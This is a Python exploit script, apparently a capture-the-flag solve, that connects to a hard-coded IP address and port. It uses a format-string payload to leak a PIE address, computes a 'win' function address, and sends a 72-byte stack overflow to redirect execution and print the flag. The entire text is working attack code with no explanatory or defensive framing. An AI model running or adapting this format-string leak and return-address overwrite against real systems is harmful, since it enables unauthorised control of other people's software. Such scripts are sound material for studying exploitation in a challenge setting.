
import socket
import struct
import re

HOST = "34.100.195.217"
PORT = 5000

s = socket.create_connection((HOST, PORT))

def recv_until(marker):
    data = b""
    while marker not in data:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
    return data

# Stage 1: Leak PIE address
s.sendall(b"LEAK:%15$p\n")
data = recv_until(b"Enter input again:")

print(data.decode(errors="replace"))

match = re.search(rb"LEAK:(0x[0-9a-fA-F]+)", data)
if not match:
    raise Exception("Could not obtain PIE leak")

leak = int(match.group(1), 16)

base = leak - 0x120c
win = base + 0x1169

print(f"[+] PIE base: {hex(base)}")
print(f"[+] pf():     {hex(win)}")

# Stage 2: Return-to-win
payload = b"A" * 72 + struct.pack("<Q", win)[:6]

if any(c in b"\x09\x0a\x0b\x0c\x0d\x20" for c in payload[72:]):
    raise Exception("Address contains scanf whitespace; reconnect and retry")

s.sendall(payload + b"\n")

# Retrieve flag
while True:
    data = s.recv(4096)
    if not data:
        break
    print(data.decode(errors="replace"), end="")
